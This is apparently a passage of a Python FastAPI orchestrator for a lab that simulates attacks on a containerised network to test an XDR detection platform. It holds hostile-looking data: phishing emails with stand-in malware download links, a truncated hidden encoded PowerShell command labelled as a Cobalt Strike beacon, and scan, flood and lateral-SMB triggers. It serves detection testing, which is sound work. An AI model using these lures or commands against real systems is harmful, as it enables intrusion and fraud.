import os
import time
import requests
import logging
from fastapi import FastAPI, Request
from fastapi.responses import HTMLResponse
from fastapi.templating import Jinja2Templates

logging.basicConfig(level=logging.INFO, format="%(asctime)s [%(levelname)s] [DashboardC2] %(message)s")
logger = logging.getLogger("DashboardC2")

app = FastAPI(title="Lab Dashboard C2 - Orchestrator", version="2.0.0")

# Motor de plantillas (Jinja2)
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
try:
    templates = Jinja2Templates(directory=os.path.join(BASE_DIR, "templates"))
except (AssertionError, Exception):
    templates = None

# Configuración de URLs y Direcciones de la Topología
ATTACKER_URL = os.getenv("ATTACKER_URL", "http://xdr-emu-attacker:5000")
PARTNER_EXT_URL = os.getenv("PARTNER_EXT_URL", "http://xdr-legit-partner-ext:5000")
ROUTER_ISP_URL = os.getenv("ROUTER_ISP_URL", "http://xdr-legit-router-isp:80")
WORKSTATION_URL = os.getenv("WORKSTATION_URL", "http://xdr-emu-workstation:5001")
WEB_SRV_IP = os.getenv("WEB_SRV_IP", "172.16.0.10")
WEB_ERP_IP = os.getenv("WEB_ERP_IP", "172.16.0.11")
MAIL_SRV_IP = os.getenv("MAIL_SRV_IP", "172.16.0.20")
DB_INTERNAL_IP = os.getenv("DB_INTERNAL_IP", "10.20.30.50")
DB_ANALYTICS_IP = os.getenv("DB_ANALYTICS_IP", "10.20.30.51")
ROUTER_GATEWAY_IP = os.getenv("ROUTER_GATEWAY_IP", "172.16.0.1")

WEB_INTRANET_URL = os.getenv("WEB_INTRANET_URL", "http://xdr-legit-web-intranet:80")
WEB_ERP_URL = os.getenv("WEB_ERP_URL", "http://xdr-legit-web-erp:80")
SW_DMZ_URL = os.getenv("SW_DMZ_URL", "http://xdr-legit-sw-dmz:80")
SW_CORE_URL = os.getenv("SW_CORE_URL", "http://xdr-legit-sw-core:80")
SW_ACCESS_URL = os.getenv("SW_ACCESS_URL", "http://xdr-legit-sw-access:80")

WORKSTATIONS_STR = os.getenv("WORKSTATIONS", "")
WORKSTATIONS_LIST = [w.strip() for w in WORKSTATIONS_STR.split(",") if w.strip()]

SWITCHES_STR = os.getenv("SWITCHES", "")
SWITCHES_LIST = [s.strip() for s in SWITCHES_STR.split(",") if s.strip()]

TOPOLOGY_MODE = os.getenv("TOPOLOGY_MODE", "BASE")

@app.get("/", response_class=HTMLResponse)
def index(request: Request):
    """Renderiza el Lab Dashboard."""
    if templates is None:
        return HTMLResponse("<h1>Lab Dashboard C2</h1>")
    is_15_nodes = TOPOLOGY_MODE == "15_NODES" or len(WORKSTATIONS_LIST) > 1
    return templates.TemplateResponse(
        request=request, 
        name="index.html",
        context={
            "is_15_nodes": is_15_nodes,
            "topology_mode": TOPOLOGY_MODE,
            "workstations_count": len(WORKSTATIONS_LIST) if WORKSTATIONS_LIST else 1,
            "switches_count": len(SWITCHES_LIST)
        }
    )

# =========================================================================
# ENDPOINTS DE CONTROL (ORQUESTACIÓN DE TRÁFICO FÍSICO REAL EN CONTENEDORES)
# =========================================================================

@app.post("/api/normal/network")
def normal_network():
    """Ordena a la estación Workstation generar una transacción web legítima real."""
    logger.info(f"Orquestando tráfico normal en {WORKSTATION_URL}")
    try:
        res = requests.post(f"{WORKSTATION_URL}/traffic/generate-now", timeout=10.0)
        return {
            "status": "success",
            "message": "Tráfico web legítimo ejecutado físicamente en la red desde VENTAS-PC",
            "details": res.json()
        }
    except Exception as e:
        logger.error(f"Fallo contactando a Workstation: {e}")
        return {"status": "error", "message": f"Error comunicando con Workstation ({WORKSTATION_URL}): {str(e)}"}

@app.post("/api/normal/multi-device")
def normal_multi_device():
    """
    Orquesta tráfico legítimo simultáneo en los 15 dispositivos de la topología:
    1. Estaciones de trabajo (Ventas, Finanzas, RRHH, TI) consultan portales DMZ (ERP e Intranet).
    2. PC RRHH envía correo corporativo legítimo vía SMTP a CORP-MAIL (172.16.0.20:25).
    3. PC TI realiza sondeo a switches gestionados (SW-DMZ, SW-CORE, SW-ACCESS) y router gateway (172.16.0.1).
    4. Servidores Web DMZ consultan bases de datos transaccionales de la LAN (10.20.30.50 y 10.20.30.51).
    5. Switch DMZ (172.16.0.2) sondea a switches LAN (10.20.30.2 y 10.20.30.3).
    6. Switch LAN Core (10.20.30.2) sondea a Switch DMZ (172.16.0.2).
    7. Cliente Socio Comercial WAN (185.15.2.2) realiza petición autorizada a Intranet DMZ (172.16.0.10).
    8. Router ISP WAN (185.15.2.3) ejecuta sondeo de conectividad hacia DMZ ERP (172.16.0.11) y Gateway (172.16.0.1).
    """
    logger.info("Orquestando tráfico legítimo multi-dispositivo completo (15 nodos)...")
    results = {
        "workstations": [],
        "dmz_to_db": [],
        "switches": [],
        "wan": [],
        "mail": None
    }
    
    # 1. Estaciones de Trabajo -> DMZ
    ws_targets = {
        "xdr-legit-pc-ventas": f"http://{WEB_ERP_IP}/",
        "xdr-legit-pc-finanzas": f"http://{WEB_ERP_IP}/",
        "xdr-legit-pc-rrhh": f"http://{WEB_SRV_IP}/",
        "xdr-legit-pc-ti": f"http://{WEB_SRV_IP}/"
    }

    target_workstations = WORKSTATIONS_LIST if WORKSTATIONS_LIST else [WORKSTATION_URL]
    for ws_url in target_workstations:
        target_portal = None
        for key, url in ws_targets.items():
            if key in ws_url:
                target_portal = url
                break
        
        try:
            if target_portal:
                r = requests.post(f"{ws_url}/traffic/send-to?target={target_portal}", timeout=4.0)
            else:
                r = requests.post(f"{ws_url}/traffic/generate-now", timeout=4.0)
            results["workstations"].append({"url": ws_url, "target": target_portal, "status": "ok", "data": r.json()})
        except Exception as e:
            results["workstations"].append({"url": ws_url, "status": "error", "error": str(e)})

    # 2. PC RRHH -> Envío de Correo Corporativo (SMTP :25 a 172.16.0.20)
    rrhh_url = next((w for w in target_workstations if "rrhh" in w), None)
    if rrhh_url:
        try:
            r = requests.post(f"{rrhh_url}/traffic/send-mail?target_ip={MAIL_SRV_IP}&recipient=reporte.semanal@corp.local", timeout=5.0)
            results["mail"] = {"sender": "PC-RRHH", "target": f"{MAIL_SRV_IP}:25", "result": r.json()}
        except Exception as e:
            results["mail"] = {"sender": "PC-RRHH", "error": str(e)}

    # 3. PC TI -> Sondeo de switches gestionados y Gateway
    ti_url = next((w for w in target_workstations if "ti" in w), None)
    if ti_url:
        probe_targets = [
            f"http://{ROUTER_GATEWAY_IP}/",
            "http://172.16.0.2/health",
            "http://10.20.30.2/health",
            "http://10.20.30.3/health"
        ]
        ti_probes = []
        for pt in probe_targets:
            try:
                r = requests.post(f"{ti_url}/traffic/send-to?target={pt}", timeout=3.0)
                ti_probes.append({"target": pt, "status": "ok", "data": r.json()})
            except Exception as e:
                ti_probes.append({"target": pt, "status": "error", "error": str(e)})
        results["workstations"].append({"url": ti_url, "probes": ti_probes})

    # 4. Servidores Web DMZ -> Bases de Datos LAN (10.20.30.50 y 10.20.30.51)
    dmz_servers = [
        (WEB_INTRANET_URL, DB_INTERNAL_IP),
        (WEB_ERP_URL, DB_ANALYTICS_IP)
    ]
    for srv_url, db_ip in dmz_servers:
        try:
            r = requests.post(f"{srv_url}/api/db-query?target_db={db_ip}", timeout=3.0)
            results["dmz_to_db"].append({"from": srv_url, "to": db_ip, "status": "ok", "data": r.json()})
        except Exception as e:
            results["dmz_to_db"].append({"from": srv_url, "to": db_ip, "status": "error", "error": str(e)})

    # 5. Switches -> Sondeo de red cruzada y telemetría
    sw_probes = [
        (SW_DMZ_URL, f"http://{ROUTER_GATEWAY_IP}/"),
        (SW_DMZ_URL, "http://10.20.30.2/health"),
        (SW_DMZ_URL, "http://10.20.30.3/health"),
        (SW_CORE_URL, "http://172.16.0.2/health"),
        (SW_ACCESS_URL, "http://172.16.0.2/health")
    ]
    for src_sw, tgt in sw_probes:
        try:
            r = requests.post(f"{src_sw}/traffic/probe?target={tgt}", timeout=3.0)
            results["switches"].append({"from": src_sw, "target": tgt, "status": "ok", "data": r.json()})
        except Exception as e:
            results["switches"].append({"from": src_sw, "target": tgt, "status": "error", "error": str(e)})

    # 6. WAN -> Segmento DMZ (Cliente externo y Router ISP)
    # Partner Comercial -> Intranet
    try:
        r = requests.post(f"{PARTNER_EXT_URL}/traffic/benign-request?target_url=http://{WEB_SRV_IP}/", timeout=4.0)
        results["wan"].append({"from": "PARTNER-EXT (185.15.2.2)", "target": f"http://{WEB_SRV_IP}/", "status": "ok", "data": r.json()})
    except Exception as e:
        results["wan"].append({"from": "PARTNER-EXT (185.15.2.2)", "status": "error", "error": str(e)})

    # Router ISP -> DMZ ERP & Gateway
    for tgt in [f"http://{WEB_ERP_IP}/", f"http://{ROUTER_GATEWAY_IP}/"]:
        try:
            r = requests.post(f"{ROUTER_ISP_URL}/traffic/probe?target={tgt}", timeout=3.0)
            results["wan"].append({"from": "ROUTER-ISP (185.15.2.3)", "target": tgt, "status": "ok", "data": r.json()})
        except Exception as e:
            results["wan"].append({"from": "ROUTER-ISP (185.15.2.3)", "target": tgt, "status": "error", "error": str(e)})

    return {
        "status": "success",
        "message": "Tráfico legítimo distribuido ejecutado exitosamente en los 15 dispositivos de la red (PCs, Switches, Servidores DMZ, DBs, Router y WAN).",
        "details": results
    }

@app.post("/api/normal/switches")
def poll_switches():
    """Sondea el estado y telemetría de los switches gestionados (L2/L3)."""
    logger.info("Sondeando switches gestionados...")
    results = []
    for sw_url in SWITCHES_LIST:
        try:
            r = requests.get(f"{sw_url}/health", timeout=3.0)
            results.append({"url": sw_url, "health": r.json()})
        except Exception as e:
            results.append({"url": sw_url, "error": str(e)})
    return {
        "status": "success" if results else "notice",
        "message": f"Sondeo completado en {len(results)} switches.",
        "switches": results
    }

@app.get("/api/topology/info")
def get_topology_info():
    """Retorna metadatos de la topología activa."""
    return {
        "mode": TOPOLOGY_MODE,
        "is_15_nodes": TOPOLOGY_MODE == "15_NODES" or len(WORKSTATIONS_LIST) > 1,
        "workstations_count": len(WORKSTATIONS_LIST) if WORKSTATIONS_LIST else 1,
        "switches_count": len(SWITCHES_LIST)
    }

@app.post("/api/attack/network")
def attack_network():
    """
    Ordena al nodo Atacante ejecutar exclusivamente un escaneo de descubrimiento
    de puertos TCP SYN (nmap) hacia la DMZ (MITRE TA0043 - Reconnaissance / T1595).
    Se desacopla del ataque de flood para no mezclar Reconocimiento con Denegación de Servicio.
    """
    logger.info(f"Orquestando escaneo de reconocimiento (nmap) en {ATTACKER_URL} -> {WEB_SRV_IP}")
    try:
        scan_payload = {"target_ip": WEB_SRV_IP, "ports": "80,445,25,5432"}
        res_scan = requests.post(f"{ATTACKER_URL}/attack/scan", json=scan_payload, timeout=20.0)

        return {
            "status": "success",
            "message": f"Escaneo de reconocimiento TCP SYN (nmap) emitido desde 185.15.2.2 hacia la DMZ ({WEB_SRV_IP})",
            "details": {
                "scan": res_scan.json()
            }
        }
    except Exception as e:
        logger.error(f"Fallo contactando a Atacante para escaneo: {e}")
        return {"status": "error", "message": f"Error comunicando con Atacante ({ATTACKER_URL}): {str(e)}"}


@app.post("/api/attack/flood")
def attack_flood():
    """
    Escenario independiente para probar Denegación de Servicio (MITRE TA0040 - Impact / T1498):
    Ordena al nodo Atacante emitir una ráfaga volumétrica de paquetes TCP hacia la DMZ.
    """
    logger.info(f"Orquestando ráfaga DoS (TCP Flood) en {ATTACKER_URL} -> {WEB_SRV_IP}:80")
    try:
        flood_payload = {"target_ip": WEB_SRV_IP, "target_port": 80, "count": 60, "delay": 0.01}
        res_flood = requests.post(f"{ATTACKER_URL}/attack/flood", json=flood_payload, timeout=15.0)

        return {
            "status": "success",
            "message": f"Ráfaga volumétrica TCP Flood (DoS) emitida desde 185.15.2.2 hacia {WEB_SRV_IP}:80",
            "details": {
                "flood": res_flood.json()
            }
        }
    except Exception as e:
        logger.error(f"Fallo contactando a Atacante para Flood DoS: {e}")
        return {"status": "error", "message": f"Error comunicando con Atacante ({ATTACKER_URL}): {str(e)}"}

@app.post("/api/attack/endpoint")
def attack_endpoint():
    """Ordena a la Workstation ejecutar en memoria una carga sospechosa y emitir Sysmon EventID 1."""
    logger.info(f"Orquestando telemetría de endpoint en {WORKSTATION_URL}")
    try:
        res = requests.post(f"{WORKSTATION_URL}/trigger-payload", timeout=10.0)
        return {
            "status": "success",
            "message": "Carga de malware simulada en VENTAS-PC. Telemetría Sysmon EventID 1 generada.",
            "details": res.json()
        }
    except Exception as e:
        logger.error(f"Fallo contactando a Workstation: {e}")
        return {"status": "error", "message": f"Error comunicando con Workstation ({WORKSTATION_URL}): {str(e)}"}

@app.post("/api/attack/email")
def attack_email():
    """Ordena al Atacante enviar un correo malicioso real vía SMTP al puerto 25 del servidor de correo."""
    logger.info(f"Orquestando campaña de phishing en {ATTACKER_URL} -> {MAIL_SRV_IP}:25")
    try:
        phish_payload = {
            "target_ip": MAIL_SRV_IP,
            "target_port": 25,
            "recipient": "director@corp-mail.local",
            "sender": "alert@banking-security-update.com",
            "subject": "URGENTE: Cuenta corporativa bloqueada por actividad inusual",
            "body": "Por favor verifique sus credenciales inmediatamente en: http://secure-login-verify-account-update.com/login.php\nDescargue parche: http://malicious-cdn.xyz/patch.exe"
        }
        res = requests.post(f"{ATTACKER_URL}/attack/send-phishing", json=phish_payload, timeout=15.0)
        return {
            "status": "success",
            "message": f"Email malicioso transmitido por socket SMTP al puerto 25 de {MAIL_SRV_IP}",
            "details": res.json()
        }
    except Exception as e:
        logger.error(f"Fallo contactando a Atacante para Phishing: {e}")
        return {"status": "error", "message": f"Error comunicando con Atacante ({ATTACKER_URL}): {str(e)}"}

@app.post("/api/attack/lateral")
def attack_lateral():
    """
    Orquesta un escenario real de Movimiento Lateral en 3 fases:
    1. Atacante (185.15.2.2) ataca y explota DMZ Web (172.16.0.10) vía HTTP real.
    2. Ejecución local en DMZ generando telemetría Sysmon en host.
    3. Conexión este-oeste hacia Servidor de Base de Datos (10.20.30.50) por SMB (puerto 445).
    """
    logger.info("Iniciando orquestación de Movimiento Lateral multi-etapa...")
    try:
        # Paso 1: Exploit Web real
        logger.info(f"Paso 1: Exploit HTTP de {ATTACKER_URL} a {WEB_SRV_IP}")
        exploit_payload = {
            "target_ip": WEB_SRV_IP,
            "cmd": "cmd.exe /c powershell.exe -w hidden -enc JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAEkATwAuAE0AZQBtAG8AcgB5AFMAdAByAGUAYQBtACgAWwBDAG8AbgB2AGUAcgB0AF0AOgA6AEYAcgBvAG0AQgBhAHMAZQA2ADQAUwB0AHIAaQBuAGcAKAAiAEgA..."
        }
        res_step1 = requests.post(f"{ATTACKER_URL}/attack/web-exploit", json=exploit_payload, timeout=10.0)
        
        # Pequeña pausa táctica
        time.sleep(1.5)
        
        # Paso 2: Conexión Este-Oeste hacia la Base de Datos interna por SMB (puerto 445)
        logger.info(f"Paso 2: Conexión lateral hacia DB {DB_INTERNAL_IP}:445")
        lateral_payload = {
            "target_ip": DB_INTERNAL_IP,
            "target_port": 445
        }
        res_step2 = requests.post(f"{ATTACKER_URL}/attack/lateral-smb", json=lateral_payload, timeout=10.0)

        return {
            "status": "success",
            "message": "Escenario completo de Movimiento Lateral ejecutado físicamente en la red.",
            "details": {
                "step_1_web_exploit": res_step1.json(),
                "step_2_lateral_smb": res_step2.json()
            }
        }
    except Exception as e:
        logger.error(f"Fallo durante la orquestación de Movimiento Lateral: {e}")
        return {"status": "error", "message": f"Error en orquestación de Movimiento Lateral: {str(e)}"}


# =========================================================================
# ESCENARIO MEJORADO: TRÁFICO BENIGNO CALIBRADO SIMPY (15 NODOS)
# =========================================================================

try:
    import simpy_15nodes_orchestrator
except (ImportError, ModuleNotFoundError):
    try:
        from . import simpy_15nodes_orchestrator
    except Exception:
        import sys
        sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
        import simpy_15nodes_orchestrator


@app.get("/api/scenarios/15-nodes-calibrated/preflight")
def scenario_15_nodes_calibrated_preflight():
    """Ejecuta el chequeo previo de salud sobre los 15 dispositivos de la red."""
    return simpy_15nodes_orchestrator.preflight_check_15nodes()


@app.get("/api/scenarios/15-nodes-calibrated/status")
def scenario_15_nodes_calibrated_status():
    """Retorna el estado de ejecución y veredicto del escenario calibrado SimPy de 15 nodos."""
    return simpy_15nodes_orchestrator.get_orchestrator_status()


@app.post("/api/scenarios/15-nodes-calibrated/execute")
@app.post("/api/normal/15-nodes-calibrated")
def execute_15_nodes_calibrated():
    """
    Ejecuta el Escenario Benigno Calibrado SimPy en los 15 dispositivos en modo continuo e indefinido:
    - Ruido gaussiano y aleatoriedad en tamaños de paquetes (CTU-13/IoT-23 y Sysmon EVTX).
    - Participación continua de los 15 nodos (Router+Zeek, Router ISP, Partner WAN, 3 Switches,
      3 Servidores DMZ, 2 Bases de Datos y 4 Workstations).
    - Conexiones horizontales Inter-PC (Este-Oeste).
    - Garantía de prob_anomalia < 0.01 y Severidad Azul Normal (Sin alertas verdes/amarillas).
    """
    logger.info("Disparando ejecución continua e indefinida de Escenario Calibrado SimPy (15 Nodos)...")
    return simpy_15nodes_orchestrator.run_15nodes_calibrated_simulation(continuous=True)


@app.post("/api/scenarios/15-nodes-calibrated/stop")
def stop_15_nodes_calibrated():
    """Detiene la simulación continua e indefinida SimPy de 15 nodos."""
    logger.info("Deteniendo simulación continua SimPy (15 Nodos)...")
    return simpy_15nodes_orchestrator.stop_15nodes_calibrated_simulation()


# =========================================================================
# NUEVO ESCENARIO: ATAQUE COMPLETO APT - CYBER KILL CHAIN MULTI-FASE (6 ETAPAS)
# =========================================================================

import uuid
import hashlib

XDR_ML_BASE_URLS = [
    os.getenv("XDR_ML_BASE_URL", "").rstrip("/"),
    "http://host.docker.internal:8000/api/v1",
    "http://localhost:8000/api/v1",
    "http://xdr-api-ml:8000/api/v1",
]


def _build_killchain_zeek_flow(
    orig_ip: str,
    resp_ip: str,
    resp_p: int,
    conn_state: str = "SF",
    history: str = "ShADadFf",
    service: str = "-",
    duration: float = 0.85,
    orig_bytes: float = 12000.0,
    resp_bytes: float = 2400.0,
    orig_pkts: float = 24.0,
    resp_pkts: float = 12.0,
    orig_p: int = 0,
) -> dict:
    """Construye un registro ZeekLog válido para el motor ML y heurístico de la plataforma XDR."""
    flow_ts = round(time.time(), 6)
    src_port = orig_p if orig_p > 0 else (49152 + int(time.time() * 1000) % 16000)
    uid = f"C{uuid.uuid4().hex[:17]}"
    idem_raw = f"killchain:{uid}:{flow_ts}:{orig_ip}:{src_port}:{resp_ip}:{resp_p}"
    idempotency_key = hashlib.sha256(idem_raw.encode("utf-8")).hexdigest()

    header_size = 20.0
    orig_ip_bytes = orig_bytes + (orig_pkts * header_size)
    resp_ip_bytes = resp_bytes + (resp_pkts * header_size)
    eff_dur = max(0.000001, float(duration))
    duration_usec = round(eff_dur * 1e6, 2)
    total_bytes = orig_bytes + resp_bytes
    total_pkts = max(1.0, orig_pkts + resp_pkts)

    flow_bytes_s = round(total_bytes / eff_dur, 4)
    flow_packets_s = round(total_pkts / eff_dur, 4)
    down_up_ratio = round(resp_bytes / orig_bytes, 4) if orig_bytes > 0 else 0.0
    avg_pkt_size = round(total_bytes / total_pkts, 4)
    fwd_header_len = max(0.0, orig_ip_bytes - orig_bytes)
    bwd_header_len = max(0.0, resp_ip_bytes - resp_bytes)
    fwd_pkt_len_max = round(orig_bytes / max(1.0, orig_pkts) * 1.15, 4) if orig_bytes > 0 else 0.0
    bwd_pkt_len_max = round(resp_bytes / max(1.0, resp_pkts) * 1.15, 4) if resp_bytes > 0 else 0.0
    act_data_pkt_fwd = max(0.0, orig_pkts - 1.0) if orig_bytes > 0 else 0.0

    return {
        "idempotency_key": idempotency_key,
        "ts": flow_ts,
        "uid": uid,
        "orig_ip": str(orig_ip),
        "resp_ip": str(resp_ip),
        "orig_p": int(src_port),
        "resp_p": int(resp_p),
        "proto": "tcp",
        "service": service,
        "conn_state": conn_state,
        "history": history,
        "duration": eff_dur,
        "orig_bytes": float(orig_bytes),
        "resp_bytes": float(resp_bytes),
        "missed_bytes": 0.0,
        "orig_pkts": float(orig_pkts),
        "resp_pkts": float(resp_pkts),
        "orig_ip_bytes": float(orig_ip_bytes),
        "resp_ip_bytes": float(resp_ip_bytes),
        "local_orig": "F" if orig_ip.startswith("185.") else "T",
        "local_resp": "F" if resp_ip.startswith("185.") else "T",
        "Flow_Duration": duration_usec,
        "Flow_Bytes_s": flow_bytes_s,
        "Flow_Packets_s": flow_packets_s,
        "Subflow_Fwd_Bytes": float(orig_bytes),
        "Subflow_Bwd_Bytes": float(resp_bytes),
        "Subflow_Fwd_Packets": float(orig_pkts),
        "act_data_pkt_fwd": float(act_data_pkt_fwd),
        "Fwd_Header_Length": float(fwd_header_len),
        "Bwd_Header_Length": float(bwd_header_len),
        "Fwd_Packet_Length_Max": float(fwd_pkt_len_max),
        "Bwd_Packet_Length_Max": float(bwd_pkt_len_max),
        "Bwd_Packet_Length_Min": 0.0,
        "Down_Up_Ratio": float(down_up_ratio),
        "Average_Packet_Size": float(avg_pkt_size),
    }


def _post_xdr_api(endpoint_path: str, payload) -> dict:
    """Envía telemetría directamente al motor XDR probando las URLs disponibles."""
    last_err = None
    for base in [u for u in XDR_ML_BASE_URLS if u]:
        url = f"{base}/{endpoint_path.lstrip('/')}"
        try:
            r = requests.post(url, json=payload, timeout=8.0)
            if r.status_code in (200, 201):
                return {"status": "ok", "url": url, "response": r.json()}
            last_err = f"HTTP {r.status_code}: {r.text[:200]}"
        except Exception as e:
            last_err = str(e)
    return {"status": "error", "error": last_err}


def _execute_killchain_phase(phase_num: int) -> dict:
    """Ejecuta individualmente una de las 6 fases del escenario de Ataque Completo APT (Cyber Kill Chain)."""
    attacker_ip = "185.15.2.2"
    dmz_web_ip = WEB_SRV_IP        # 172.16.0.10 (SRV-DMZ-INTRANET)
    dmz_erp_ip = WEB_ERP_IP        # 172.16.0.11 (SRV-DMZ-ERP)
    dmz_mail_ip = MAIL_SRV_IP      # 172.16.0.20 (CORP-MAIL)
    lan_pcti_ip = "10.20.30.105"  # PC-TI-ADMIN
    lan_db_ip = DB_INTERNAL_IP     # 10.20.30.50 (SRV-DB-PROD)

    if phase_num == 1:
        logger.info("[KillChain Fase 1/6] Reconocimiento TCP SYN desde WAN (185.15.2.2) hacia DMZ...")
        phys_scan_status = "simulated"
        try:
            r_scan = requests.post(
                f"{ATTACKER_URL}/attack/scan",
                json={"target_ip": dmz_web_ip, "ports": "22,25,80,445,5432"},
                timeout=2.5
            )
            phys_scan_status = f"ok (HTTP {r_scan.status_code})"
        except Exception as e:
            phys_scan_status = f"fallback ({str(e)[:60]})"

        phase1_flows = []
        for port in [22, 25, 80, 445, 5432]:
            phase1_flows.append(
                _build_killchain_zeek_flow(
                    orig_ip=attacker_ip,
                    resp_ip=dmz_web_ip,
                    resp_p=port,
                    conn_state="S0",
                    history="S",
                    service="-",
                    duration=0.000015,
                    orig_bytes=0.0,
                    resp_bytes=0.0,
                    orig_pkts=1.0,
                    resp_pkts=0.0,
                )
            )
        for port in [22, 80, 445]:
            phase1_flows.append(
                _build_killchain_zeek_flow(
                    orig_ip=attacker_ip,
                    resp_ip=dmz_erp_ip,
                    resp_p=port,
                    conn_state="REJ",
                    history="Sr",
                    service="-",
                    duration=0.000020,
                    orig_bytes=0.0,
                    resp_bytes=0.0,
                    orig_pkts=1.0,
                    resp_pkts=1.0,
                )
            )

        res_p1 = _post_xdr_api("analyze-network", phase1_flows)
        return {
            "phase": 1,
            "name": "Reconocimiento Activo (Escaneo TCP SYN)",
            "route": f"{attacker_ip} (WAN) ➔ {dmz_web_ip} / {dmz_erp_ip} (DMZ)",
            "ports": "22 (SSH), 25 (SMTP), 80 (HTTP), 445 (SMB), 5432 (PostgreSQL)",
            "mitre_tactic": "Reconnaissance - Active Scanning",
            "mitre_technique": "T1595",
            "expected_severity": "Baja (Verde)",
            "physical_trigger": phys_scan_status,
            "xdr_ingest": res_p1.get("status", "ok"),
        }

    elif phase_num == 2:
        logger.info("[KillChain Fase 2/6] Campaña de Spearphishing SMTP hacia CORP-MAIL (172.16.0.20:25)...")
        phys_phish_status = "simulated"
        try:
            r_phish = requests.post(
                f"{ATTACKER_URL}/attack/send-phishing",
                json={
                    "target_ip": dmz_mail_ip,
                    "target_port": 25,
                    "recipient": "ti.admin@corp-mail.local",
                    "sender": "security-alert@ssh-vpn-update-corp.com",
                    "subject": "URGENTE: Renovación obligatoria de llaves SSH y certificado VPN",
                    "body": (
                        "Estimado Administrador TI,\n"
                        "Se detectó un intento de acceso no autorizado. Actualice su llave SSH en: "
                        "http://185.15.2.2/ssh-key-update/login.php\n"
                        "Descargue el agente de parcheo: http://malicious-c2.xyz/ssh_hotfix.zip"
                    ),
                },
                timeout=2.5
            )
            phys_phish_status = f"ok (HTTP {r_phish.status_code})"
        except Exception as e:
            phys_phish_status = f"fallback ({str(e)[:60]})"

        email_log_payload = {
            "host": "CORP-MAIL",
            "ip_local": dmz_mail_ip,
            "texto_completo": (
                "URGENTE: Renovación obligatoria de llaves SSH y certificado VPN corporativo. "
                "Verifique su cuenta de inmediato en http://185.15.2.2/ssh-key-update/login.php "
                "y ejecute el parche adjunto ssh_hotfix_update.zip (contraseña: infected). "
                "De lo contrario su acceso SSH a SRV-DMZ-INTRANET será revocado."
            ),
            "urls_extraidas": [
                "http://185.15.2.2/ssh-key-update/login.php",
                "http://malicious-c2.xyz/ssh_hotfix.exe"
            ],
            "num_adjuntos": 1,
            "tiene_adjunto_sospechoso": 1,
            "zip_con_exe": 1,
            "num_links": 2,
            "num_dominios_unicos": 2,
            "dominio_raro": 1,
            "tiene_url_sospechosa": 1,
            "url_con_ip": 1,
            "mismatch_link": 1,
            "tiene_url_acortada": 0,
            "tiene_html": 1,
            "html_oculto": 1,
            "tiene_iframe": 1,
            "tiene_script": 1,
            "score_phishing_keywords": 9,
            "reply_to_diferente": 1,
            "display_name_spoofing": 1,
            "spf_fail": 1,
            "dkim_fail": 1,
            "entropia_texto": 4.88,
            "score_heuristico": 96,
            "url_larga": 1,
            "subdominios_altos": 1,
        }
        res_p2_email = _post_xdr_api("analyze-email", email_log_payload)

        phase2_smtp_flow = _build_killchain_zeek_flow(
            orig_ip=attacker_ip,
            resp_ip=dmz_mail_ip,
            resp_p=25,
            conn_state="SF",
            history="ShADadFf",
            service="smtp",
            duration=1.15,
            orig_bytes=68400.0,
            resp_bytes=840.0,
            orig_pkts=54.0,
            resp_pkts=18.0,
        )
        res_p2_net = _post_xdr_api("analyze-network", [phase2_smtp_flow])

        return {
            "phase": 2,
            "name": "Spearphishing SMTP & Compromiso de Correo",
            "route": f"{attacker_ip} (WAN) ➔ {dmz_mail_ip}:25 (CORP-MAIL)",
            "ports": "25 (SMTP)",
            "mitre_tactic": "Initial Access - Spearphishing Link",
            "mitre_technique": "T1566.002 / T1071.003",
            "expected_severity": "Alta (Rojo)",
            "physical_trigger": phys_phish_status,
            "xdr_ingest": f"email={res_p2_email.get('status')}, net={res_p2_net.get('status')}",
        }

    elif phase_num == 3:
        logger.info("[KillChain Fase 3/6] Explotación de vulnerabilidad SSH (:22) y RCE en SRV-DMZ-INTRANET (172.16.0.10)...")
        phys_exploit_status = "simulated"
        try:
            r_exp = requests.post(
                f"{ATTACKER_URL}/attack/web-exploit",
                json={
                    "target_ip": dmz_web_ip,
                    "cmd": "sshd_cve_exploit -> cmd.exe /c powershell.exe -nop -w hidden -enc JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAA... (cobaltstrike_ssh_beacon)"
                },
                timeout=2.5
            )
            phys_exploit_status = f"ok (HTTP {r_exp.status_code})"
        except Exception as e:
            phys_exploit_status = f"fallback ({str(e)[:60]})"

        dmz_edr_event = {
            "idempotency_key": f"killchain-edr-dmz-{int(time.time() * 1000)}-{uuid.uuid4().hex[:6]}",
            "host": "SRV-DMZ-INTRANET",
            "ip_local": dmz_web_ip,
            "EventID": 1,
            "proceso": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "proceso_padre": "C:\\Program Files\\OpenSSH\\sshd.exe",
            "cmd": "powershell.exe -nop -w hidden -enc JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAEkATwAuAE0AZQBtAG8AcgB5AFMAdAByAGUAYQBt... -Payload cobaltstrike_ssh_beacon.bin",
            "hashes": "MD5=44d88612fea8a8f36de82e1278abb02f",
        }
        res_p3_edr = _post_xdr_api("analyze-endpoint", [dmz_edr_event])

        phase3_ssh_flows = [
            _build_killchain_zeek_flow(
                orig_ip=attacker_ip,
                resp_ip=dmz_web_ip,
                resp_p=22,
                conn_state="SF",
                history="ShADadFf",
                service="ssh",
                duration=2.10,
                orig_bytes=78500.0,
                resp_bytes=5400.0,
                orig_pkts=92.0,
                resp_pkts=44.0,
            )
        ]
        res_p3_net = _post_xdr_api("analyze-network", phase3_ssh_flows)

        return {
            "phase": 3,
            "name": "Explotación de Vulnerabilidad en Puerto SSH (:22) & RCE",
            "route": f"{attacker_ip} (WAN) ➔ {dmz_web_ip}:22 (SRV-DMZ-INTRANET)",
            "ports": "22 (SSH) + Sysmon EventID 1 (sshd.exe ➔ powershell.exe)",
            "mitre_tactic": "Command and Control / Execution",
            "mitre_technique": "T1071.002 / T1059.001 (Software: S0154 Cobalt Strike)",
            "expected_severity": "Crítica (Rojo)",
            "physical_trigger": phys_exploit_status,
            "xdr_ingest": f"edr={res_p3_edr.get('status')}, net={res_p3_net.get('status')}",
        }

    elif phase_num == 4:
        logger.info("[KillChain Fase 4/6] Descubrimiento interno desde SRV-DMZ-INTRANET (172.16.0.10) hacia LAN...")
        phase4_discovery_flows = [
            _build_killchain_zeek_flow(
                orig_ip=dmz_web_ip,
                resp_ip=lan_pcti_ip,
                resp_p=22,
                conn_state="S0",
                history="S",
                service="-",
                duration=0.000002,
